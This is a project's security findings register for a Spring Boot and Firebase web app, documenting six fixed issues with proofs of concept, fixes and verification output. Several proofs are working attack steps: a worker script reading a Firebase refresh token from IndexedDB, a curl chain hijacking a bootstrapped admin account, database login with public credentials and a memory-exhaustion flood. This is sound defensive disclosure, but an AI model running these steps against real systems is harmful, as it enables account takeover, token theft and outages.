# Security findings

The register of the security problems found in this project: in reviews, by the scanners (CodeQL, Dependabot) or by testing. Each finding has an ID, a proof of concept, a fix, and two git tags that mark the code before and after the fix, so anyone can check out both states and reproduce the problem and the fix.

A finding is not a judgement on whoever wrote the code. Most of them are caught in review, before they reach `main`, which is the point of reviewing.

## Rules

- Proofs of concept run **only against a local instance** (`just dev`). Never against a hosted service, a teammate's machine or a system that is not ours.
- No real accounts, passwords, tokens or user data in a proof of concept or in this file.
- A finding that is still open on `main` and is serious (critical or high) is described here only once it is fixed. Until then it lives in a private report, never in a public issue. Teammates use the same form as everybody else: see the [security policy](../../SECURITY.md).

## Git tags

| Tag | Points to |
| --- | --- |
| `audit/F-NN-vulnerable` | A commit where the finding reproduces. It can be on a pull request's branch: the tag keeps the commit after the branch is deleted. |
| `audit/F-NN-fixed` | The first commit where it no longer reproduces, usually the merge of the fix. |
| `audit-baseline` | Later: the MVP on `main` before the security hardening tasks, the reference state for the automated scans. |

Tags are never moved or deleted. To check out a state:

```bash
git fetch --tags
git switch --detach audit/F-01-vulnerable
```

Go back with `git switch main`.

## Severity

The severity is our rating of the risk for this application, with the same levels as in [Code scanning (CodeQL)](../../CONTRIBUTING.md#code-scanning-codeql): critical, high, medium, low. The CVSS 3.1 base score and the CWE are given for reference; the base score does not know what the disclosed information is, so it can be higher than our rating.

## Index

| ID | Title | Severity | Status | Vulnerable | Fixed |
| --- | --- | --- | --- | --- | --- |
| [F-01](#f-01-error-responses-disclose-framework-internals) | Error responses disclose framework internals | Low | Fixed in #13 | `audit/F-01-vulnerable` (`3f10685`) | `audit/F-01-fixed` (`c8d799d`) |
| [F-02](#f-02-the-firebase-session-is-readable-from-the-run-worker) | The Firebase session is readable from the Run worker | Medium, High once Run exists | Fixed in #76 | `audit/F-02-vulnerable` (`0f25014`) | `audit/F-02-fixed` (`24ee851`) |
| [F-03](#f-03-the-admin-bootstrap-adopts-a-strangers-account) | The admin bootstrap adopts a stranger's account | High | Fixed in #65 | `audit/F-03-vulnerable` (`50a43a4`) | `audit/F-03-fixed` (`5eb463a`) |
| [F-04](#f-04-the-development-database-is-open-to-the-network) | The development database is open to the network | Medium | Fixed in #66 | `audit/F-04-vulnerable` (`50a43a4`) | `audit/F-04-fixed` (`2798712`) |
| [F-05](#f-05-the-profile-claims-of-a-token-are-not-validated) | The profile claims of a token are not validated | Low | Fixed in #67 | `audit/F-05-vulnerable` (`50a43a4`) | `audit/F-05-fixed` (`75d4248`) |
| [F-06](#f-06-a-large-request-body-can-stop-the-backend) | A large request body can stop the backend | Medium | Fixed in #81 | `audit/F-06-vulnerable` (`a1661ab`) | `audit/F-06-fixed` (`609da0a`) |

## F-01: Error responses disclose framework internals

| | |
| --- | --- |
| Severity | Low |
| CWE | [CWE-209](https://cwe.mitre.org/data/definitions/209.html) Generation of Error Message Containing Sensitive Information, [CWE-756](https://cwe.mitre.org/data/definitions/756.html) Missing Custom Error Page |
| CVSS 3.1 | 5.3, `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| Affected | Backend error handling: `GlobalExceptionHandler` and the errors it does not handle |
| Found | Review of #13 (SCRUM-235), before the merge |
| Vulnerable | `audit/F-01-vulnerable` → `3f10685` |
| Fixed | `audit/F-01-fixed` → `c8d799d`, the merge of #13 |

### Description

`docs/api-conventions.md` says that every error is a ProblemDetail with a short message for the client. In `3f10685` this holds only for the errors that `GlobalExceptionHandler` handles, and some of those still copy the exception's own message into `detail`:

1. **404:** `detail` is Spring's internal message, which shows that an unknown API path falls through to the static resource handler.
2. **405 and 406** are not handled by `GlobalExceptionHandler`. A 405 gets Spring Boot's default JSON body (`timestamp`, `status`, `error`, `path`), a 406 an empty body.
3. **A URL that Tomcat rejects** (for example an encoded `/`) gets Tomcat's default HTML error page.
4. **Latent:** `handleBadRequest` returns `ex.getMessage()` for `MethodArgumentTypeMismatchException` and `MissingServletRequestParameterException`. These messages contain Java type names (for example `required type 'java.util.UUID'`). No endpoint in `3f10685` takes a typed parameter yet, so this cannot be triggered over HTTP; it becomes reachable with the first one, such as `GET /api/v1/problems/{id}`.

### Impact

An attacker learns the framework and the server (Spring Boot on Tomcat) and part of how requests are routed, without logging in. This does not give access to anything by itself, but it narrows the search for known vulnerabilities of those components. The inconsistent formats also break the contract that the generated API client relies on.

### Proof of concept

On `audit/F-01-vulnerable`, start the backend (`just infra`, then `just dev-backend`), then:

```bash
curl -i http://localhost:8080/api/v1/does-not-exist
curl -i -X POST http://localhost:8080/api/v1/ping
curl -i -H 'Accept: application/xml' http://localhost:8080/api/v1/ping
curl -i 'http://localhost:8080/api/v1/a%2Fb'
```

Responses observed on 2 December 2026 (headers shortened):

```text
HTTP/1.1 404
Content-Type: application/problem+json
{"detail":"No static resource api/v1/does-not-exist for request '/api/v1/does-not-exist'.","instance":"/api/v1/does-not-exist","status":404,"title":"Resource not found","type":"https://kodeling/errors/not-found"}

HTTP/1.1 405
Allow: GET
Content-Type: application/json
{"timestamp":"2026-12-02T14:42:37.365Z","status":405,"error":"Method Not Allowed","path":"/api/v1/ping"}

HTTP/1.1 406
Content-Length: 0

HTTP/1.1 400
Content-Type: text/html;charset=utf-8
<!doctype html><html lang="en"><head><title>HTTP Status 400 – Bad Request</title>…
```

### Fix

As requested in the review of #13:

- Extend `ResponseEntityExceptionHandler` (or set `spring.mvc.problemdetails.enabled=true`), so 405, 406, 415 and the other framework errors become ProblemDetail.
- Add a last `@ExceptionHandler(Exception.class)` that logs the exception and returns a generic 500 ProblemDetail without its message.
- Use fixed texts in `detail`: for a 404 "Resource not found", for a type mismatch or a missing parameter only the parameter's name.
- The Tomcat HTML page for rejected URLs is produced before Spring sees the request; turning it into ProblemDetail is optional. At least check that it never shows the Tomcat version (it does not in `3f10685`).

### Verification

Checked on 22 December 2026 on `audit/F-01-fixed`, with the same four requests (headers shortened):

```text
HTTP/1.1 404
Content-Type: application/problem+json
{"detail":"Resource not found","instance":"/api/v1/does-not-exist","status":404,"title":"Not found","type":"https://kodeling/errors/not-found"}

HTTP/1.1 405
Allow: GET
Content-Type: application/problem+json
{"detail":"Method 'POST' is not supported.","instance":"/api/v1/ping","status":405,"title":"Method Not Allowed"}

HTTP/1.1 406
Content-Type: application/problem+json
{"detail":"Acceptable representations: [application/json, application/*+json, application/yaml].","instance":"/api/v1/ping","status":406,"title":"Not Acceptable"}

HTTP/1.1 400
Content-Type: text/html;charset=utf-8
<!doctype html><html lang="en"><head><title>HTTP Status 400 – Bad Request</title>…
```

- The 404, 405 and 406 are ProblemDetail, without internal messages. `PingControllerTest` covers the 404 and the 405, `GlobalExceptionHandlerTest` the type mismatch.
- **Accepted:** a URL that Tomcat rejects still gets Tomcat's HTML page. It is sent before Spring sees the request, and it does not show the Tomcat version.
- On `main` after #60, the first two requests answer `401` (also ProblemDetail) when they have no token, because these routes now need a sign in.

## F-02: The Firebase session is readable from the Run worker

| | |
| --- | --- |
| Severity | Medium while Run does not exist, High once it does (#35) |
| CWE | [CWE-922](https://cwe.mitre.org/data/definitions/922.html) Insecure Storage of Sensitive Information, [CWE-668](https://cwe.mitre.org/data/definitions/668.html) Exposure of Resource to Wrong Sphere |
| CVSS 3.1 | 8.1, `AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N`, rated for the app with Run |
| Affected | Frontend sign in: `getFirebaseAuth` in `frontend/src/auth/firebase.ts` |
| Found | Check of the branch of #28, before its pull request |
| Vulnerable | `audit/F-02-vulnerable` → `0f25014` |
| Fixed | `audit/F-02-fixed` → `24ee851`, the merge of #76 |

### Description

The [browser execution spike](../design/browser-execution-and-editor-spike.md#security-analysis--mitigations-for-in-browser-run) decided to create Firebase Auth with `initializeAuth(app, { persistence: browserLocalPersistence })`, and not with `getAuth()`. In `0f25014` it is created with `getAuth(app)`, which keeps the session, with its refresh token, in IndexedDB.

Run will execute the user's Python with Pyodide in a Web Worker on the same origin. A worker cannot access `localStorage`, but it can open IndexedDB, and Python reaches it through Pyodide's `js` module.

### Impact

Someone shares a "solution" that also reads the session. A user who pastes it and presses Run gives away their refresh token. With it, an attacker gets new ID tokens from any machine and uses the API as that user. If the user is an admin, this includes the admin routes.

Run is not built yet, so no untrusted code runs in the page today. The content security policy planned for the worker (`connect-src 'self'`) makes it harder to send the token out, but it does not stop the code from reading it.

### Proof of concept

On `audit/F-02-vulnerable`, start the app with `just dev`, with `.env` copied from `.env.example`. Create a test account at http://localhost:5173/register, then paste this in the browser's console. The worker stands in for Run; it prints the length of the token, not the token.

```js
const source = `
  const open = indexedDB.open('firebaseLocalStorageDb');
  open.onsuccess = () => {
    if (!open.result.objectStoreNames.contains('firebaseLocalStorage')) return postMessage('no session');
    const all = open.result.transaction('firebaseLocalStorage').objectStore('firebaseLocalStorage').getAll();
    all.onsuccess = () => {
      const user = all.result.map((row) => row.value).find((value) => value?.stsTokenManager);
      postMessage(user ? user.email + ', refresh token of ' + user.stsTokenManager.refreshToken.length + ' characters' : 'no session');
    };
  };`
const worker = new Worker(URL.createObjectURL(new Blob([source])))
worker.onmessage = (event) => console.log('The worker reads:', event.data)
```

Observed on 22 December 2026:

```text
The worker reads: s1797935228675@example.com, refresh token of 204 characters
```

The whole chain was also reproduced locally, against the emulator:

1. Python code in a Pyodide 314.0.8 module worker read the same refresh token, through `from js import indexedDB`.
2. Outside the browser, the emulator's token endpoint exchanged it for a new ID token.
3. `GET /api/v1/me` on the backend from `main` (`4cae4be`) answered `200` with the victim's profile.

### Fix

#76 creates Firebase Auth as decided in the spike, in `frontend/src/auth/firebase.ts`:

```ts
const instance = initializeAuth(app, { persistence: browserLocalPersistence })
```

The session then stays in `localStorage`, which workers cannot access. A script injected in the page itself (XSS) could still read it, so user content must stay escaped or sanitized, and the worker still needs its own content security policy (#35).

### Verification

On `audit/F-02-fixed`, after a sign in with a new browser profile, the same snippet prints `The worker reads: no session`, and the user is still signed in after a reload. A browser that signed in before the fix can keep the old session in IndexedDB: clear the site data first.

Checked on 29 December 2026 on `a4f52fa`, the last commit of #76 that changes code, with the real backend and the emulator. `firebase.test.ts` checks the setting.

## F-03: The admin bootstrap adopts a stranger's account

| | |
| --- | --- |
| Severity | High |
| CWE | [CWE-283](https://cwe.mitre.org/data/definitions/283.html) Unverified Ownership |
| CVSS 3.1 | 8.1, `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`, rated for the app with the admin panel |
| Affected | First admins: `AdminAccountBootstrap` and `UserAuthorizationFilter` |
| Found | Security audit of `main` at `50a43a4`, 24 December 2026 |
| Vulnerable | `audit/F-03-vulnerable` → `50a43a4` |
| Fixed | `audit/F-03-fixed` → `5eb463a`, the merge of #65 |

### Description

At startup, the backend creates the admins listed in `ADMIN_BOOTSTRAP_EMAILS`. Sign-up is open and nobody checks who owns an address, so a stranger can register one of these addresses before the first startup. In `50a43a4` the backend then adopts the stranger's account: it sets the bootstrap password, revokes the refresh tokens and gives the account the role `ADMIN`.

The new password does not undo what the stranger prepared. An email change requested before the startup can still be completed after it:

1. The stranger registers the admin's address and asks to change it to their own, but does not confirm the change yet.
2. The backend starts and adopts the account.
3. The stranger confirms the change. The account now has their address, so they reset its password and sign in.
4. The backend finds the user by the Firebase uid, which is still the same, so the role is `ADMIN`.

This is a variant of the *unexpired email change* attack described in [Pre-hijacked accounts](https://www.usenix.org/conference/usenixsecurity22/presentation/sudhodanan) (Sudhodanan and Paverd, 2022).

### Impact

A stranger without an account becomes an admin. They must know or guess an address from the list and register it before the first startup that uses it, so the attack complexity is high.

`50a43a4` has no admin endpoints yet, so the role opens nothing there. But it stays in the database: once the admin panel is deployed, the stranger controls the problems, the users and the settings.

### Proof of concept

On `audit/F-03-vulnerable`, with `.env` copied from `.env.example`. The database and the Auth emulator must be empty: `just db-reset` deletes the local database, and the emulator forgets its accounts when it stops. Do not start the backend yet:

```bash
just db-reset
just infra
just auth-emulator
```

In a second terminal (bash), register the admin's address and ask to change it:

```bash
AUTH=http://127.0.0.1:9099
auth() { curl -s "$AUTH/identitytoolkit.googleapis.com/v1/accounts:$1?key=demo" -H 'Content-Type: application/json' -d "$2"; }
field() { node -pe "JSON.parse(require('fs').readFileSync(0)).$1"; }
token() { auth signInWithPassword "{\"email\":\"$1\",\"password\":\"$2\",\"returnSecureToken\":true}" | field idToken; }
code() { curl -s "$AUTH/emulator/v1/projects/demo-kodeling/oobCodes" | field 'oobCodes.at(-1).oobCode'; }

auth signUp '{"email":"admin@example.com","password":"stranger-pass-1"}' > /dev/null
auth sendOobCode "{\"requestType\":\"VERIFY_AND_CHANGE_EMAIL\",\"idToken\":\"$(token admin@example.com stranger-pass-1)\",\"newEmail\":\"stranger@example.net\"}" > /dev/null
```

Start the backend in a third terminal with `just dev-backend`. When it is up, it has adopted the account. Back in the second terminal, complete the change. The emulator's list of codes stands in for the stranger's inbox: both codes are sent to `stranger@example.net`.

```bash
auth update "{\"oobCode\":\"$(code)\"}" > /dev/null
auth sendOobCode '{"requestType":"PASSWORD_RESET","email":"stranger@example.net"}' > /dev/null
auth resetPassword "{\"oobCode\":\"$(code)\",\"newPassword\":\"stranger-pass-2\"}" > /dev/null

api() { curl -s -w '\n%{http_code}\n' "http://localhost:8080/api/v1/$1" -H "Authorization: Bearer $(token stranger@example.net stranger-pass-2)" "${@:2}"; }
api me/password -H 'Content-Type: application/json' -d '{"newPassword":"stranger-pass-2"}'
sleep 2 # a sign-in in the same second as the password change is refused
api me
```

The first answer is for the password change that every new admin must make, the second is the profile. Observed on 28 December 2026 (shortened):

```text
204
{"id":"01a2bcae-f313-775c-9198-6ffa10682601","email":"admin@example.com","displayName":"Administrator","role":"ADMIN",…}
200
```

Tested only on the Auth emulator, not on a real Firebase project.

### Fix

#65 makes two changes:

- The bootstrap no longer gives the role to an existing account, unless the database already lists that account as an admin. It deletes the account and creates a new one, with a new uid.
- `UserAuthorizationFilter` accepts an admin only if the email in the token is the one in the database. Otherwise the answer is `403`.

On the emulator the second change is the one that stops the attack. The emulator ties a pending email change to the address, not to the account, so the change reaches the new account too. The new flow is described in [Creating the first admins at startup](../design/flows.md#2-creating-the-first-admins-at-startup).

### Verification

Checked on 28 December 2026 on `audit/F-03-fixed`, with the same steps:

```text
{"detail":"Access denied","status":403,"title":"Forbidden","type":"https://kodeling/errors/forbidden"}
403
{"detail":"Access denied","status":403,"title":"Forbidden","type":"https://kodeling/errors/forbidden"}
403
```

- `AdminBootstrapServiceTest` covers the replaced account, `UserAuthorizationTest` the changed email.
- **Accepted:** on the emulator the stranger can still move the new account to their own address, but every request from it is refused. The real admin cannot sign in until the next startup, which creates the account again.

## F-04: The development database is open to the network

| | |
| --- | --- |
| Severity | Medium |
| CWE | [CWE-1392](https://cwe.mitre.org/data/definitions/1392.html) Use of Default Credentials, [CWE-668](https://cwe.mitre.org/data/definitions/668.html) Exposure of Resource to Wrong Sphere |
| CVSS 3.1 | 8.8, `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected | Development setup: the ports of PostgreSQL and of the grader in `docker-compose.yml` |
| Found | Security audit of `main` at `50a43a4`, 24 December 2026 |
| Vulnerable | `audit/F-04-vulnerable` → `50a43a4` |
| Fixed | `audit/F-04-fixed` → `2798712`, the merge of #66 |

### Description

`docker-compose.yml` publishes PostgreSQL with `"${POSTGRES_PORT:-5432}:5432"`. Without an address in front of the port, Docker publishes it on every network interface of the machine, not only on `localhost`. The password is the one in `.env.example`, which is public, and the user `kodeling` is a superuser. The port of the grader is published in the same way.

### Impact

Unless a firewall blocks the port, anyone on the same network as a developer, for example on the university's Wi-Fi, can sign in to that developer's local database. They can read and change everything in it, for example give a user the role `ADMIN`. As a superuser, they can also run commands inside the container.

Our rating is lower than the base score because this affects only development machines, while the container runs, and the local data is fictitious.

### Proof of concept

On `audit/F-04-vulnerable`, with `.env` copied from `.env.example`. Replace `192.0.2.10` with the network address of your own machine:

```bash
just infra
docker compose ps --format '{{.Service}}: {{.Ports}}'
docker run --rm -e PGPASSWORD=change-me postgres:18 psql -h 192.0.2.10 -U kodeling -d kodeling \
  -c "SELECT current_user, rolsuper FROM pg_roles WHERE rolname = current_user"
```

Observed on 28 December 2026:

```text
postgres: 0.0.0.0:5432->5432/tcp
 current_user | rolsuper
--------------+----------
 kodeling     | t
(1 row)
```

### Fix

#66 publishes both ports only on the loopback address:

```yaml
ports:
  - "127.0.0.1:${POSTGRES_PORT:-5432}:5432"
```

A container created before the fix keeps its open port, also when Docker restarts it. After you pull the fix, run `just infra` once: it replaces the container and keeps the data.

### Verification

Checked on 28 December 2026 on `audit/F-04-fixed`, with the same commands:

```text
postgres: 127.0.0.1:5432->5432/tcp
psql: error: connection to server at "192.0.2.10", port 5432 failed: Connection refused
	Is the server running on that host and accepting TCP/IP connections?
```

The backend still reaches the database through `localhost`. No automated test covers this, because it is a setting of the development environment.

## F-05: The profile claims of a token are not validated

| | |
| --- | --- |
| Severity | Low |
| CWE | [CWE-1284](https://cwe.mitre.org/data/definitions/1284.html) Improper Validation of Specified Quantity in Input, [CWE-755](https://cwe.mitre.org/data/definitions/755.html) Improper Handling of Exceptional Conditions |
| CVSS 3.1 | 4.3, `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:L` |
| Affected | First request of a new user: `UserSyncService` and `UserAuthorizationFilter` |
| Found | Security audit of `main` at `50a43a4`, 24 December 2026 |
| Vulnerable | `audit/F-05-vulnerable` → `50a43a4` |
| Fixed | `audit/F-05-fixed` → `75d4248`, the merge of #67 |

### Description

At the first request of a new user, the backend stores the email and the display name from their ID token. The signature of the token proves that Firebase issued it, not that the text in it is safe: the user chooses the display name, in the sign-up form or directly through Firebase's API. `50a43a4` checks only that the two are not empty:

1. **Length:** a name of 4000 characters is stored and returned by `GET /api/v1/me`.
2. **Control characters:** PostgreSQL does not accept a NUL character in a text. The exception leaves the filter, so the client gets a `403` "Access denied", although this was not an access decision, and every such request writes a stack trace to the log.

### Impact

A user can store a much longer name than any page expects, fill the log with stack traces, and get a `403` that hides the real error. The rating is Low because nobody else's data or access is affected.

### Proof of concept

On `audit/F-05-vulnerable`, start the app with `just dev`, with `.env` copied from `.env.example`. Then, in bash, create two users in the emulator and ask for their profiles:

```bash
auth() { curl -s "http://127.0.0.1:9099/identitytoolkit.googleapis.com/v1/accounts:$1?key=demo" -H 'Content-Type: application/json' -d "$2"; }
field() { node -pe "JSON.parse(require('fs').readFileSync(0)).$1"; }

for name in "$(printf 'A%.0s' {1..4000})" 'nul\u0000name'; do
  user="{\"email\":\"user$RANDOM@example.com\",\"password\":\"fictitious-1\",\"displayName\":\"$name\",\"returnSecureToken\":true}"
  token=$(auth signUp "$user" | field idToken)
  curl -s -w '\n%{http_code}\n' http://localhost:8080/api/v1/me -H "Authorization: Bearer $token" | cut -c1-160
done
```

Observed on 28 December 2026 (shortened):

```text
{"id":"01a2bcb0-023a-7998-bfc4-a673b445fd9b","email":"user21742@example.com","displayName":"AAAAAAAAAAAAAAAAAAAA…
200
{"detail":"Access denied","status":403,"title":"Forbidden","type":"https://kodeling/errors/forbidden"}
403
```

The log of the backend shows the real cause of the second answer: `ERROR: invalid byte sequence for encoding "UTF8": 0x00`.

### Fix

#67 accepts an email of at most 254 characters and a display name of at most 100, both without control characters. Otherwise the answer is `400`. A database error in the filter is logged and answered with a `500` ProblemDetail, not with a `403`.

### Verification

Checked on 28 December 2026 on `audit/F-05-fixed`, with the same commands:

```text
{"detail":"A valid email and display name are required","status":400,"title":"Bad Request","type":"https://kodeling/errors/bad-request"}
400
{"detail":"A valid email and display name are required","status":400,"title":"Bad Request","type":"https://kodeling/errors/bad-request"}
400
```

`UserSyncServiceTest` covers the length and the control characters, `UserAuthorizationFilterTest` the database error.

## F-06: A large request body can stop the backend

| | |
| --- | --- |
| Severity | Medium |
| CWE | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) Allocation of Resources Without Limits or Throttling |
| CVSS 3.1 | 6.5, `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` |
| Affected | Every endpoint that reads a JSON body, for example `POST /api/v1/submissions` |
| Found | Comparison of `main` at `a1661ab` with the OWASP ASVS, 29 December 2026 |
| Vulnerable | `audit/F-06-vulnerable` → `a1661ab` |
| Fixed | `audit/F-06-fixed` → `609da0a`, the merge of #81 |

### Description

Tomcat limits the size of form data, but not of a JSON body. In `a1661ab` the backend reads the whole body into memory and only then checks it. `POST /submissions` refuses code over 8 KB, but by then a body of 100 MB is already in memory. The limit of submissions per minute does not help either, because it is checked even later.

A request without a token is refused before its body is read, so the attacker needs an account. Sign-up is open.

### Impact

One user with one computer can use up the memory of the backend. The other requests then fail too, and the backend can stop answering for everybody until somebody starts it again. No data is read or changed.

### Proof of concept

On `audit/F-06-vulnerable`, with `.env` copied from `.env.example`. The backend gets a heap of 300 MB, because the free hosting plans have little memory; with a larger heap it takes more requests. Start each command in its own terminal (bash):

```bash
just infra
just auth-emulator
JAVA_TOOL_OPTIONS=-Xmx300m just dev-backend
```

In another terminal, in an empty folder, create a user, send one body of 100 MB, then 30 of 19 MB at the same time:

```bash
auth() { curl -s "http://127.0.0.1:9099/identitytoolkit.googleapis.com/v1/accounts:$1?key=demo" -H 'Content-Type: application/json' -d "$2"; }
field() { node -pe "JSON.parse(require('fs').readFileSync(0)).$1"; }
token=$(auth signUp "{\"email\":\"user$RANDOM@example.com\",\"password\":\"fictitious-1\",\"displayName\":\"Test\",\"returnSecureToken\":true}" | field idToken)

body() { printf '{"problemSlug":"x","language":"PYTHON","code":"'; head -c "$1" /dev/zero | tr '\0' a; printf '"}'; }
submit() { curl -s -m 60 -w '\n%{http_code}\n' http://localhost:8080/api/v1/submissions -H "Authorization: Bearer $token" -H 'Content-Type: application/json' --data-binary @"$1"; }

body 100000000 > one.json
body 19000000 > many.json
submit one.json
for i in $(seq 30); do submit many.json | tail -n 1 >> codes.txt & done; wait
sort codes.txt | uniq -c
curl -s -m 10 -o /dev/null -w '%{http_code}\n' http://localhost:8080/healthz
```

Observed on 31 December 2026:

```text
{"detail":"An unexpected error occurred","status":500,"title":"Internal server error","type":"https://kodeling/errors/internal"}
500
      4 400
     26 500
000
```

`000` means that `/healthz` did not answer in 10 seconds. The log of the backend shows `java.lang.OutOfMemoryError: Java heap space`. The first request failed every time. After the 30 requests, the backend stopped answering in two of four runs, each from a clean start; in the other two it recovered.

### Fix

#81 adds `RequestBodyLimitFilter`, which refuses a body over 256 KB with a `413`. If the request declares its length, the body is not read at all. A chunked body has no declared length, so it is counted while it is read. 256 KB leaves room for the largest code an admin can allow (16 KB), even if JSON escapes every character.

### Verification

Checked on 31 December 2026 on `audit/F-06-fixed`, with the same commands:

```text
{"detail":"The request body is too large","status":413,"title":"Request too large","type":"https://kodeling/errors/request-too-large"}
413
     30 413
200
```

`RequestBodyLimitFilterTest` covers a body of exactly 256 KB, a larger one and a larger one of unknown length.
